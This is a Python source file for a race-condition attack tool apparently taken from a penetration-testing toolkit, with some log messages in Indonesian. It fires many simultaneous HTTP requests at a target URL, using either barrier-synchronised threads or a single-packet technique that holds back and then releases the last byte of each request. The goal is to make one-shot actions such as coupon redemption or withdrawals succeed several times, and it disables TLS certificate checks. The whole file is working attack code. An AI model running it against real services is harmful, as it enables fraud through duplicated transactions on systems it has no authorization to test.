#!/usr/bin/env python3
"""offensive-race-condition - single-packet and threaded race engine.

Two modes:
  --mode thread   N threads released by one Barrier (works everywhere)
  --mode packet   single-packet attack: N sockets, request minus final byte,
                  then the last byte of every request is written at once
                  (needs HTTP/1.1 keep-alive endpoints; the reliable way)

Reports how many responses were "successful" - more than one success on a
one-shot action (redeem, coupon, withdraw) is the finding.
"""
import argparse
import os
import socket
import ssl
import sys
import threading
import time
import urllib.parse

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log, net

SUCCESS_HINTS = ("success", "ok", "redeemed", "accepted", "200")


def build_request(a):
    u = urllib.parse.urlparse(a.url)
    host, port = u.hostname, u.port or (443 if u.scheme == "https" else 80)
    path = u.path or "/"
    if u.query:
        path += "?" + u.query
    body = a.data.encode() if a.data else b""
    headers = [f"{a.method} {path} HTTP/1.1", f"Host: {host}",
               "User-Agent: Mozilla/5.0", "Accept: */*", "Connection: keep-alive"]
    for h in (a.header or []):
        headers.append(h)
    if body:
        headers.append(f"Content-Length: {len(body)}")
        if not any(h.lower().startswith("content-type") for h in headers):
            headers.append("Content-Type: application/json")
    raw = ("\r\n".join(headers) + "\r\n\r\n").encode() + body
    return host, port, raw, u.scheme == "https"


def read_response(s, timeout):
    s.settimeout(timeout)
    buf = b""
    try:
        while b"\r\n\r\n" not in buf:
            chunk = s.recv(4096)
            if not chunk:
                break
            buf += chunk
        head, _, rest = buf.partition(b"\r\n\r\n")
        clen = 0
        for line in head.split(b"\r\n"):
            if line.lower().startswith(b"content-length:"):
                clen = int(line.split(b":")[1])
        while len(rest) < clen:
            chunk = s.recv(4096)
            if not chunk:
                break
            rest += chunk
        return head + b"\r\n\r\n" + rest
    except Exception:
        return buf


def mode_packet(a):
    host, port, raw, tls = build_request(a)
    n = a.n
    socks = []
    log.info(f"buka {n} koneksi ke {host}:{port}")
    for _ in range(n):
        try:
            s = socket.create_connection((host, port), timeout=a.timeout)
            if tls:
                ctx = ssl.create_default_context()
                ctx.check_hostname, ctx.verify_mode = False, ssl.CERT_NONE
                s = ctx.wrap_socket(s, server_hostname=host)
            s.sendall(raw[:-1])          # tahan byte terakhir
            socks.append(s)
        except Exception as e:
            log.warn(f"koneksi gagal: {e}")
    if not socks:
        return []
    log.info(f"{len(socks)} koneksi siap; lepas byte terakhir bersamaan")
    barrier = threading.Barrier(len(socks))

    def fire(s):
        barrier.wait()
        try:
            s.sendall(raw[-1:])
        except Exception:
            pass

    threads = [threading.Thread(target=fire, args=(s,)) for s in socks]
    [t.start() for t in threads]
    [t.join() for t in threads]

    results = []
    for s in socks:
        data = read_response(s, a.timeout)
        first = data.split(b"\r\n", 1)[0].decode("latin-1", "ignore")
        code = first.split(" ")[1] if len(first.split(" ")) > 1 else "?"
        results.append((code, len(data), data[:400].decode("latin-1", "ignore")))
        s.close()
    return results


def mode_thread(a):
    host, port, raw, tls = build_request(a)
    barrier = threading.Barrier(a.n)
    results = []
    lock = threading.Lock()

    def one():
        barrier.wait()
        try:
            s = socket.create_connection((host, port), timeout=a.timeout)
            if tls:
                ctx = ssl.create_default_context()
                ctx.check_hostname, ctx.verify_mode = False, ssl.CERT_NONE
                s = ctx.wrap_socket(s, server_hostname=host)
            s.sendall(raw)
            data = read_response(s, a.timeout)
            s.close()
            first = data.split(b"\r\n", 1)[0].decode("latin-1", "ignore")
            code = first.split(" ")[1] if len(first.split(" ")) > 1 else "?"
            with lock:
                results.append((code, len(data), data[:400].decode("latin-1", "ignore")))
        except Exception:
            with lock:
                results.append(("ERR", 0, ""))

    threads = [threading.Thread(target=one) for _ in range(a.n)]
    [t.start() for t in threads]
    [t.join() for t in threads]
    return results


def run(a):
    log.banner(f"race {a.mode}")
    t0 = time.time()
    results = mode_packet(a) if a.mode == "packet" else mode_thread(a)
    log.info(f"{len(results)} respons dalam {time.time() - t0:.2f}s")
    if not results:
        log.err("nol respons")
        return 1

    codes = {}
    for code, ln, body in results:
        codes[code] = codes.get(code, 0) + 1
    log.table(sorted(codes.items()), ["status", "count"])

    ok = [r for r in results if str(r[0]) in ("200", "201", "202")]
    distinct_bodies = {r[2][:200] for r in results}
    if len(ok) > 1:
        log.ok(f"{len(ok)} respons sukses dalam satu jendela -> RACE TERINDIKASI")
        log.info("buktikan: satu aksi seharusnya hanya boleh sukses 1x")
    elif ok:
        log.warn("hanya 1 sukses; tambah --n atau ganti endpoint")
    log.info(f"{len(distinct_bodies)} variasi body berbeda")

    if a.evidence:
        log.save(a.evidence, "race.txt",
                 "\n".join(f"{c}\t{l}\t{b[:120]}" for c, l, b in results))
    return 0


def add_args(p):
    p.add_argument("url")
    p.add_argument("--method", default="POST")
    p.add_argument("--data", default="")
    p.add_argument("--header", nargs="*", default=None)
    p.add_argument("--n", type=int, default=20)
    p.add_argument("--mode", default="packet", choices=["packet", "thread"])
    p.add_argument("--timeout", type=float, default=10)
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_race_condition", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
